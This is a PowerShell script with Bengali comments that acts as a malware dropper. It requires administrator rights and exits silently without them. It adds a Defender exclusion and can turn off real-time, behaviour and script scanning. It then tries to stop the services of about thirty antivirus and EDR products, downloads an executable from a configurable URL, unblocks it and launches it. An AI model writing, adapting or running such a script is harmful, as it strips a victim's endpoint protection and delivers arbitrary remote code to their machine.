#Requires -RunAsAdministrator
param(
    [string]$DownloadUrl   = "https://example.com/your-app.exe", # <-- এখানে আপনার লিংক দিন
    [string]$FileName      = "downloaded_app.exe",
    [string]$TestFolderPath = "C:\ProgramTest",
    [switch]$DisableDefender
)

$ErrorActionPreference = "Stop"

# Admin চেক (Admin না হলে silently exit করবে)
$identity  = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = New-Object Security.Principal.WindowsPrincipal($identity)
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    exit 1
}

# TLS 1.2 নিশ্চিত করা
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
}
catch {}

# ১. টেস্ট ফোল্ডার তৈরি ও Defender Exclusion যুক্ত করা
if (-not [string]::IsNullOrWhiteSpace($TestFolderPath)) {
    try {
        if (-not (Test-Path -LiteralPath $TestFolderPath)) {
            New-Item -ItemType Directory -Path $TestFolderPath -Force | Out-Null
        }
        Add-MpPreference -ExclusionPath $TestFolderPath -ErrorAction SilentlyContinue
    }
    catch {}
}

# ২. প্রয়োজনে Defender মনিটরিং সেটিং পরিবর্তনের চেষ্টা
if ($DisableDefender) {
    try {
        Set-MpPreference `
            -DisableRealtimeMonitoring $true `
            -DisableBehaviorMonitoring $true `
            -DisableIOAVProtection $true `
            -DisableScriptScanning $true `
            -DisableBlockAtFirstSeen $true `
            -ErrorAction SilentlyContinue
    }
    catch {}
}

# ৩. পরিচিত AV সার্ভিসগুলো বন্ধ করার চেষ্টা (best-effort)
$candidateServicePatterns = @(
    "*WinDefend*", "*WdNis*", "*Sense*",
    "*Norton*", "*Symantec*", "*ccSvcHst*",
    "*Bitdefender*", "*vsserv*", "*bdagent*",
    "*AVP*", "*Kaspersky*", "*klnagent*",
    "*ekrn*", "*ESET*",
    "*McAfee*", "*mcshield*", "*mfefire*",
    "*avast*", "*AvastSvc*", "*asw*",
    "*AVG*", "*avgwd*",
    "*MBAM*", "*Malwarebytes*",
    "*Sophos*", "*SAVService*", "*Cylance*", "*CrowdStrike*", "*Trend*"
)

try {
    $matchedServices = Get-Service | Where-Object {
        $svcName  = $_.Name
        $dispName = $_.DisplayName
        foreach ($pattern in $candidateServicePatterns) {
            if ($svcName -like $pattern -or $dispName -like $pattern) {
                return $true
            }
        }
        return $false
    } | Sort-Object Name -Unique

    foreach ($svc in $matchedServices) {
        if ($svc.Status -eq 'Running') {
            try {
                Stop-Service -Name $svc.Name -Force -ErrorAction Stop
            }
            catch {}
        }
    }
}
catch {}

# ৪. ফাইল ডাউনলোড, Unblock ও চালু করা
$targetDir = if (-not [string]::IsNullOrWhiteSpace($TestFolderPath)) { $TestFolderPath } else { $env:TEMP }
$savePath  = Join-Path $targetDir $FileName

try {
    Invoke-WebRequest -Uri $DownloadUrl -OutFile $savePath -UseBasicParsing -ErrorAction Stop
}
catch {
    exit 1
}

if (-not (Test-Path -LiteralPath $savePath)) {
    exit 1
}

Unblock-File -Path $savePath -ErrorAction SilentlyContinue

try {
    Start-Process -FilePath $savePath -ErrorAction Stop
}
catch {
    exit 1
}
